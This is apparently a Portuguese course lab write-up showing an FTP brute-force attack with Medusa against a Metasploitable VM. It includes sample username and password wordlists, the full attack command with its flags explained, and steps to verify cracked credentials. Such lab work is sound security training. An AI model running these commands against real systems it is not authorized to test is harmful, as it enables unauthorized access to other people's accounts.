# DIO - Santander - Cibersegurança 2025

## Autor
🔸[wprotheus](https://github.com/wprotheus)

---

### Força bruta FTP (Medusa)

#### 1. Cenário

- Alvo: Metasploitable FTP (porta 21)
- Objetivo: encontrar combo usuário/senha fraca.

#### 2. Wordlists exemplo (pequena para teste)

***users.txt***
```bash
root
msfadmin
ftp
admin
test
```

***pass.txt***
```bash
password
password123
msfadmin
123456
admin
ftp
```

#### 3. Comando Medusa (FTP)

##### Formato básico
```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 10 -f
```

##### Explicação:
```
-h : host alvo
-U : arquivo usernames
-P : arquivo passwords
-M : módulo (ftp)
-t 10 : threads (paralelismo)
-f : sair quando encontrar credencial válida (fail-fast)
```

#### 4. Validação e evidência

- Captura da saída: ```medusa ... | tee results/ftp_medusa.txt```
- Após credencial válida, testar login manual:
```bash
ftp 192.168.56.102
# ou usar ncftp / lftp para validar
```

Screenshot do terminal + arquivo ```results/ftp_medusa.txt.```
